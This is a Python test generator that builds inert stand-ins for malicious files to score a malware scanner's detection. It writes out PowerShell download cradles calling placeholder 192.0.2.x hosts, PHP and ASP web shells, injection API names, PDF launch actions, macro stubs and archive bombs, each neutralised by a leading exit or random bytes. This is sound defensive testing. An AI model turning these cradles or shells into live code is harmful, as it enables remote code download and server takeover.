"""Harmless stand-ins for malicious files, and ordinary files, made from numbers: case N is always the same.

A stand-in has the outward marks of a bad file (header, names, markers) and random bytes where code would be. Scripts end
before the marked line, programs have no code. Nothing here runs, and nothing is written to disk.
"""
import base64
import bz2
import collections
import gzip
import hashlib
import io
from pathlib import Path
import random
import struct
import sys
import tarfile
import zipfile

REPO = Path(__file__).resolve().parents[2]
sys.path.insert(0, str(REPO / "daemon" / "karamazov-avd"))
import scanner  # noqa: E402

RULES = REPO / "daemon" / "rules" / "yara" / "karamazov-malware.yar"
WORDS = ("report invoice meeting budget project customer delivery order summary plan garden recipe travel photo music school "
         "holiday contract address number total monthly update version network printer").split()
SCAN = None


def prose(r, n):
    return " ".join(r.choice(WORDS) for _ in range(n)).encode()


def swap_case(r, text):
    return "".join(c.upper() if r.random() < .5 else c.lower() for c in text)


def wide(text):
    return b"\xff\xfe" + text.encode("utf-16-le")


def pe(r, names=(), sections=((".text", 0x60000020),), dense=False, body=None):
    head = bytearray(b"MZ" + bytes(58) + struct.pack("<I", 0x80) + bytes(64))
    raw = 0x80 + 24 + 224 + 40 * len(sections)
    head += b"PE\0\0" + struct.pack("<HHIIIHH", 0x14C, len(sections), r.randrange(0x50000000, 0x68000000), 0, 0, 224, 0x102) + bytes(224)
    data = b""
    for name, flags in sections:
        part = r.randbytes(r.randrange(2000, 5000)) if dense else bytes(r.choice(b"\0\0\0\x8b\x55\xe8abc") for _ in range(600))
        head += struct.pack("<8sIIIIIIHHI", name.encode(), len(part), 0x1000, len(part), raw + len(data), 0, 0, 0, 0, flags)
        data += part
    return bytes(head) + data + b"\0".join(n.encode() for n in names) + (body or b"")


def elf(r, words=(), dense=False):
    part = r.randbytes(3000) if dense else bytes(r.choice(b"\0\0\0\x48\x89abc") for _ in range(700))
    part += b"\0".join(words)
    off = 64 + len(part)
    head = b"\x7fELF\x02\x01\x01" + bytes(9) + struct.pack("<HHIQQQIHHHHHH", 2, 62, 1, 0x400000, 0, off, 0, 64, 56, 0, 64, 2, 0)
    return head + part + bytes(64) + struct.pack("<IIQQQQIIQQ", 1, 1, 6, 0, 64, len(part), 0, 0, 16, 0)


def zipped(r, members, stored=False, comment=b""):
    out = io.BytesIO()
    with zipfile.ZipFile(out, "w", zipfile.ZIP_STORED if stored else zipfile.ZIP_DEFLATED) as z:
        for name, data in members:
            z.writestr(zipfile.ZipInfo(name, (2026, r.randrange(1, 13), r.randrange(1, 29), 1, 1, 1 + r.randrange(29) * 2)), data,
                       zipfile.ZIP_STORED if stored else zipfile.ZIP_DEFLATED)
        z.comment = comment
    return out.getvalue()


def tarred(members, mode="w"):
    out = io.BytesIO()
    with tarfile.open(fileobj=out, mode=mode) as t:
        for name, data in members:
            info = tarfile.TarInfo(name)
            info.size = len(data)
            t.addfile(info, io.BytesIO(data))
    return out.getvalue()


def office(r, extra=(), kind="word"):
    return zipped(r, [("[Content_Types].xml", b"<Types/>"), (f"{kind}/document.xml", b"<w:t>" + prose(r, 60) + b"</w:t>"), *extra])


INJECT = ("VirtualAllocEx", "WriteProcessMemory", "CreateRemoteThread", "NtUnmapViewOfSection", "URLDownloadToFile")
NATIVE = ("NtAllocateVirtualMemory", "NtWriteVirtualMemory", "NtCreateThreadEx", "NtProtectVirtualMemory")


def cradle(r):
    host = f"192.0.2.{r.randrange(1, 255)}"
    return "exit\n" + r.choice((
        f"IEX (New-Object Net.WebClient).DownloadString('http://{host}/{r.randrange(9999)}')",
        f"Invoke-Expression (New-Object Net.WebClient).DownloadString(\"http://{host}/a\")",
        "powershell -NoP -WindowStyle Hidden -EncodedCommand " + base64.b64encode(r.randbytes(60)).decode()))


def shell(r):
    call, var = r.choice(("system", "shell_exec", "passthru", "eval", "assert")), r.choice(("_GET", "_POST", "_REQUEST", "_COOKIE"))
    return f'<?php exit; {call}(${var}["{r.choice(WORDS)}"]); ?>'


# family -> trick -> (name of the file, its bytes). The first trick of a family is the undisguised form.
def bad(r):
    n = r.randrange(10**6)
    fam = r.choice(sorted(BAD))
    trick = r.choice(sorted(BAD[fam]))
    name, data, *mime = BAD[fam][trick](r, n)
    return fam, trick, name, data, (mime or [""])[0]


def _macro(r):
    return b"Sub AutoOpen()\nCreateObject(\"WScript.Shell\") powershell\n" + prose(r, 20)


def _pdf(r, action):
    return b"%PDF-1.7\n1 0 obj<<" + action + b">>endobj\n" + prose(r, 40) + b"\n%%EOF"


BAD = {
    "injecting program": {
        "plain": lambda r, n: (f"setup{n}.exe", pe(r, r.sample(INJECT, 4))),
        "named as a document": lambda r, n: (f"invoice{n}.pdf", pe(r)),
        "sent as an image": lambda r, n: (f"{n}", pe(r), "image/png"),
        "native calls": lambda r, n: (f"tool{n}.exe", pe(r, r.sample(NATIVE, 3))),
        "packed and writable": lambda r, n: (f"tool{n}.exe", pe(r, INJECT[:1], (("UPX0", 0xE0000020), ("UPX1", 0xE0000040)), True)),
        "two endings": lambda r, n: (f"invoice{n}.pdf.exe", pe(r, INJECT[:1])),
        "in a zip": lambda r, n: (f"invoice{n}.zip", zipped(r, [(f"invoice{n}.pdf.exe", pe(r, r.sample(INJECT, 4)))])),
        "in a zip in a zip": lambda r, n: (f"docs{n}.zip", zipped(r, [("inner.zip", zipped(r, [(f"i{n}.scr", pe(r, INJECT[:4]))]))])),
        "in a gzip": lambda r, n: (f"tool{n}.gz", gzip.compress(pe(r, r.sample(INJECT, 4)), mtime=n)),
        "in a tar.gz": lambda r, n: (f"docs{n}.tar.gz", tarred([(f"i{n}.exe", pe(r, INJECT[:4]))], "w:gz")),
        "second part of a gzip": lambda r, n: (f"docs{n}.gz", gzip.compress(b"", mtime=n) + gzip.compress(pe(r, INJECT[:4]), mtime=n)),
        "names spelled backwards": lambda r, n: (f"setup{n}.exe", pe(r, [x[::-1] for x in INJECT[:4]])),
    },
    "device malware": {
        "plain": lambda r, n: (f"bot{n}", elf(r, (b"/bin/sh", b"/dev/tcp/", b"LD_PRELOAD", b"%d" % n))),
        "packed": lambda r, n: (f"bot{n}", elf(r, (b"/bin/sh", b"dup2"), True)),
        "named as an image": lambda r, n: (f"photo{n}.jpg", elf(r)),
        "in a tar.gz": lambda r, n: (f"fw{n}.tar.gz", tarred([("bot", elf(r, (b"/bin/sh", b"/dev/tcp/")))], "w:gz")),
        "strings hidden": lambda r, n: (f"bot{n}", elf(r, (bytes(b ^ 0x5A for b in b"/bin/sh"), bytes(b ^ 0x5A for b in b"/dev/tcp/"), b"%d" % n))),
    },
    "document macro": {
        "plain": lambda r, n: (f"order{n}.docm", office(r, [("word/vbaProject.bin", _macro(r))])),
        "stored without packing": lambda r, n: (f"order{n}.docm", zipped(r, [("word/vbaProject.bin", _macro(r))], True)),
        "old format": lambda r, n: (f"order{n}.doc", b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1" + r.randbytes(200) + b"_VBA_PROJECT\0" + _macro(r)),
        "other part name": lambda r, n: (f"order{n}.docm", office(r, [(f"word/{r.choice(WORDS)}.bin", b"_VBA_PROJECT" + _macro(r))])),
        "in a zip": lambda r, n: (f"o{n}.zip", zipped(r, [(f"order{n}.docm", office(r, [("word/vbaProject.bin", _macro(r))]))])),
    },
    "active PDF": {
        "plain": lambda r, n: (f"r{n}.pdf", _pdf(r, b"/OpenAction 2 0 R/S/JavaScript/JS(app.alert)")),
        "launch": lambda r, n: (f"r{n}.pdf", _pdf(r, b"/AA<</O 3 0 R>>/OpenAction 2 0 R/S/Launch/F(cmd.exe)")),
        "names written in hex": lambda r, n: (f"r{n}.pdf", _pdf(r, b"/Open#41ction 2 0 R/S/J#61vaScript/#4aS(app.alert)")),
        "junk before the header": lambda r, n: (f"r{n}.pdf", prose(r, 20) + _pdf(r, b"/OpenAction 2 0 R/S/JavaScript/JS(app.alert)")),
    },
    "download script": {
        "plain": lambda r, n: (f"u{n}.ps1", cradle(r).encode()),
        "mixed case": lambda r, n: (f"u{n}.ps1", swap_case(r, cradle(r)).encode()),
        "two-byte text": lambda r, n: (f"u{n}.ps1", wide(cradle(r))),
        "back ticks": lambda r, n: (f"u{n}.ps1", f"exit\nI`E`X (New-Object Net.WebClient).\"Down`loadStr`ing\"('http://192.0.2.9/{n}')".encode()),
        "in a batch file": lambda r, n: (f"u{n}.bat", b"@echo off\nexit /b\n" + cradle(r).encode().replace(b"\n", b" & ")),
        "in a zip": lambda r, n: (f"u{n}.zip", zipped(r, [(f"u{n}.ps1", cradle(r).encode())])),
        "in a zip as .js": lambda r, n: (f"u{n}.zip", zipped(r, [(f"u{n}.js", b"return; new ActiveXObject('WScript.Shell').Run('powershell');" + prose(r, 9))])),
        "short option": lambda r, n: (f"u{n}.cmd", b"exit /b\npowershell -w hidden -e " + base64.b64encode(r.randbytes(60))),
    },
    "web shell": {
        "plain": lambda r, n: (f"i{n}.php", shell(r).encode()),
        "mixed case": lambda r, n: (f"i{n}.php", swap_case(r, shell(r)).replace("_get", "_GET").replace("_post", "_POST").encode()),
        "through a variable": lambda r, n: (f"i{n}.php", f'<?php exit; $f="sys"."tem"; $f($_POST["{n}"]); ?>'.encode()),
        "packed text": lambda r, n: (f"i{n}.php", b"<?php exit; eval(gzinflate(base64_decode('" + base64.b64encode(r.randbytes(90)) + b"'))); ?>"),
        "comment inside the call": lambda r, n: (f"i{n}.php", f'<?php exit; system/*{n}*/($_GET["c"]); ?>'.encode()),
        "ASP": lambda r, n: (f"i{n}.asp", f'<% Response.End : eval request("{n}") %>'.encode()),
        "in an image": lambda r, n: (f"i{n}.gif", b"GIF89a" + r.randbytes(30).replace(b"\0", b"a").replace(b"<", b"a") + shell(r).encode()),
    },
    "shortcut or image file": {
        "shortcut": lambda r, n: (f"d{n}.lnk", b"\x4c\0\0\0\x01\x14\x02\0" + r.randbytes(60) + b"powershell -enc " + base64.b64encode(r.randbytes(30))),
        "shortcut, two-byte text": lambda r, n: (f"d{n}.lnk", b"\x4c\0\0\0\x01\x14\x02\0" + r.randbytes(60) + "cmd.exe /c rem ".encode("utf-16-le") + b"%d" % n),
        "disc image": lambda r, n: (f"d{n}.iso", bytes(0x8001) + b"CD001" + r.randbytes(50) + b"INVOICE.EXE;1" + b"%d" % n),
        "HTML application": lambda r, n: (f"d{n}.hta", b"<html><hta:application id=x><script>return; new ActiveXObject('WScript.Shell')//" + prose(r, 9)),
        "notebook": lambda r, n: (f"d{n}.one", b"\xe4\x52\x5c\x7b\x8c\xd8\xa7\x4d\xae\xb1\x53\x78\xd0\x29\x96\xd3" + r.randbytes(90)),
        "shortcut in a zip": lambda r, n: (f"d{n}.zip", zipped(r, [(f"d{n}.pdf.lnk", b"\x4c\0\0\0\x01\x14\x02\0" + r.randbytes(60) + b"powershell")])),
    },
    "archive bomb": {
        "zip": lambda r, n: (f"b{n}.zip", zipped(r, [("a", bytes(r.randrange(1300000, 1600000)))])),
        "gzip": lambda r, n: (f"b{n}.gz", gzip.compress(bytes(r.randrange(1300000, 1600000)), mtime=n)),
        "zip in zip": lambda r, n: (f"b{n}.zip", _nest(r, r.randrange(4, 6))),
        "gzip, false size": lambda r, n: (f"b{n}.gz", gzip.compress(bytes(1400000), mtime=n)[:-4] + b"\1\0\0\0"),
        "zip, false size": lambda r, n: (f"b{n}.zip", _false_size(zipped(r, [("a.zip", bytes(r.randrange(300000, 600000)))]))),
        "bzip2 in tar": lambda r, n: (f"b{n}.tar.bz2", _big_bzip2(n)),
    },
}


def _big_bzip2(n):
    if not BIG:  # packed once: three megabytes of nothing
        BIG.append(bz2.compress(bytes(3 << 20)))
    return bz2.compress(tarred([(f"a{n}", b"%d" % n)])) + BIG[0] if n % 2 else BIG[0] + bz2.compress(b"%d" % n)


BIG = []


def _nest(r, depth):
    data = zipped(r, [("x", prose(r, 9))])
    for _ in range(depth):
        data = zipped(r, [("a.zip", data)], r.random() < .5)
    return data


def _false_size(data):
    out = bytearray(data)
    at = out.rindex(b"PK\1\2")
    out[at + 24:at + 28] = struct.pack("<I", 1000)
    out[22:26] = struct.pack("<I", 1000)
    return bytes(out)


OLD_COMPILER = b"\x90" * 14 + b"\x55\x8b\xec"  # space between two functions
GOOD = {
    "program of an older compiler": lambda r, n: (f"tool{n}.exe", pe(r, ("VirtualAlloc", "GetProcAddress", "LoadLibraryA")) + OLD_COMPILER * 9),
    "packed tool": lambda r, n: (f"tool{n}.exe", pe(r, ("VirtualProtect", "LoadLibraryA", "IsDebuggerPresent"), (("UPX0", 0xE0000080), ("UPX1", 0xE0000040)), True)),
    "debugger": lambda r, n: (f"debug{n}.exe", pe(r, INJECT[:3])),
    "PDF form with scripts": lambda r, n: (f"form{n}.pdf", _pdf(r, b"/OpenAction 5 0 R/AcroForm 4 0 R/AA<</F 6 0 R>>/S/JavaScript/JS(AFNumber_Format\\(2\\);)"), "application/pdf"),
    "PDF with an attachment": lambda r, n: (f"bill{n}.pdf", _pdf(r, b"/OpenAction 5 0 R/Names<</EmbeddedFiles 7 0 R>>/Type/EmbeddedFile") + b"/JS\x8f" + r.randbytes(9), "application/pdf"),  # the letters by chance; "(" and text after them would be a script
    "part of a web application": lambda r, n: (f"a{n}.php", b"<?php if (isset($_POST['host']) && ! WP_Filesystem($c)) { $db->exec($q); curl_exec($h); } " + prose(r, 9)),
    "empty database in a zip": lambda r, n: (f"db{n}.zip", zipped(r, [("app.db", b"SQLite format 3\0" + bytes(r.randrange(8000, 900000)))])),
    "letter": lambda r, n: (f"a{n}.docx", office(r)),
    "table": lambda r, n: (f"a{n}.csv", b"\n".join(b"%d,%d,%s" % (i, r.randrange(999), prose(r, 1)) for i in range(40))),
    "photo": lambda r, n: (f"a{n}.jpg", b"\xff\xd8\xff\xe0" + r.randbytes(2500), "image/jpeg"),
    "picture": lambda r, n: (f"a{n}.png", b"\x89PNG\r\n\x1a\n" + r.randbytes(2500), "image/png"),
    "PDF": lambda r, n: (f"a{n}.pdf", _pdf(r, b"/Type/Catalog/Pages 2 0 R"), "application/pdf"),
    "PDF opening at a page": lambda r, n: (f"a{n}.pdf", _pdf(r, b"/Type/Catalog/OpenAction[3 0 R/Fit]"), "application/pdf"),
    "PDF form": lambda r, n: (f"a{n}.pdf", _pdf(r, b"/Type/Catalog/AcroForm 4 0 R/Fields[]"), "application/pdf"),
    "installer": lambda r, n: (f"setup{n}.exe", pe(r, ("CreateFileW", "RegSetValueExW", "IsDebuggerPresent"), ((".text", 0x60000020), (".rsrc", 0x40000040)), True)),
    "small program": lambda r, n: (f"tool{n}.exe", pe(r, ("CreateFileW", "ReadFile", "VirtualAlloc", "GetProcAddress", "LoadLibraryA"))),
    "Linux program": lambda r, n: (f"tool{n}", elf(r, (b"/bin/sh", b"usage", b"%d" % n))),
    "photo album": lambda r, n: (f"a{n}.zip", zipped(r, [(f"{i}.jpg", b"\xff\xd8\xff" + r.randbytes(700)) for i in range(3)])),
    "program in a zip": lambda r, n: (f"a{n}.zip", zipped(r, [("readme.txt", prose(r, 30)), (f"tool{n}.exe", pe(r, ("ReadFile",)))])),
    "log in a gzip": lambda r, n: (f"a{n}.log.gz", gzip.compress(b"\n".join(b"%d %s" % (r.randrange(10**9), prose(r, 5)) for _ in range(60)), mtime=n)),
    "admin script with error options": lambda r, n: (f"a{n}.js", b"run('powershell -NoProfile \"Stop-Process -Id 4 -Force -ErrorAction SilentlyContinue\"') // " + prose(r, 9)),
    "admin script": lambda r, n: (f"a{n}.ps1", b"Get-Service | Where-Object Status -eq Running\nRestart-Service spooler\n# " + prose(r, 9)),
    "PHP page": lambda r, n: (f"a{n}.php", b"<?php include 'head.php'; echo htmlspecialchars($_GET['page']); ?>" + prose(r, 9)),
    "PHP admin tool": lambda r, n: (f"a{n}.php", b"<?php $out = shell_exec('uptime'); echo $out; // " + prose(r, 9)),
    "manual about scripts": lambda r, n: (f"a{n}.txt", b"The alias iex is short for Invoke-Expression. Avoid it. " + prose(r, 20)),
    "web page": lambda r, n: (f"a{n}.html", b"<html><script>document.title='" + prose(r, 3) + b"'</script></html>", "text/html"),
    "macro workbook": lambda r, n: (f"a{n}.xlsm", office(r, [("xl/vbaProject.bin", b"_VBA_PROJECT\0Sub Workbook_Open()\nRange(\"A1\").Select" + prose(r, 9))], "xl")),
    "old macro workbook": lambda r, n: (f"a{n}.xls", b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1" + r.randbytes(200) + b"_VBA_PROJECT\0Sub Auto_Open()\nRange" + prose(r, 9)),
    "source code in a zip": lambda r, n: (f"a{n}.zip", zipped(r, [(f"src/{w}{i}.py", b"import os\nprint(os.name)\n# " + prose(r, 9)) for i, w in enumerate(r.sample(WORDS, 9))]
                                                       + [("install.ps1", b"$ErrorActionPreference='Stop'\nInvoke-Expression $cmd\n" + prose(r, 9))])),
    "web application in a zip": lambda r, n: (f"a{n}.zip", zipped(r, [("index.php", b"<?php $handler($request); echo $_GET['p']; ?>" + prose(r, 9)), ("run.php", b"<?php exec('ls'); ?>")])),
    "sparse disc copy": lambda r, n: (f"a{n}.img.gz", gzip.compress(r.randbytes(3000) + bytes(r.randrange(20000, 90000)) + r.randbytes(3000), mtime=n)),
    "Windows script, two-byte text": lambda r, n: (f"a{n}.ps1", wide("Get-ChildItem C:\\ -Recurse # " + prose(r, 9).decode())),
    "Markdown page": lambda r, n: (f"a{n}.md", b"Run `powershell -File build.ps1` or `system()`; see `eval`. " + prose(r, 9)),
    "manual with two dots": lambda r, n: (f"guide.v{n % 9}.pdf", _pdf(r, b"/Type/Catalog/Title(C#23 and F#20)"), "application/pdf"),
    "firmware": lambda r, n: (f"fw{n}.tar.gz", tarred([("kernel", r.randbytes(1500)), ("tool", elf(r))], "w:gz")),
}


def make(n):
    """-> (is it a stand-in for a bad file, family, trick, name, bytes, declared type)"""
    r = random.Random(f"file:{n}")
    if r.random() < .7:
        return (True, *bad(r))
    fam = r.choice(sorted(GOOD))
    name, data, *mime = GOOD[fam](r, r.randrange(10**6))
    return False, fam, "", name, data, (mime or [""])[0]


def job(span, fuzzy=False):
    global SCAN
    if SCAN is None:
        SCAN = scanner.PipelineScanner(yara_rules_path=RULES)
        if not fuzzy:  # the fuzzy hash only compares with a list, which is empty here; without it a case costs a tenth
            scanner.compute_structural_tlsh = lambda _data: ""
    count, seen = collections.Counter(), set()
    for n in range(*span):
        is_bad, fam, trick, name, data, mime = make(n)
        seen.add(hashlib.blake2b(name.encode() + data, digest_size=8).digest())
        try:
            v = SCAN.scan_bytes(data, name, mime)
            what = "blocked" if v.malicious else "suspicious" if v.score >= 40 else "clean"
        except Exception as exc:  # noqa: BLE001 - a crash is a result here
            what = f"crash {type(exc).__name__}"
        count["bad" if is_bad else "good", fam, trick, what] += 1
    return count, seen
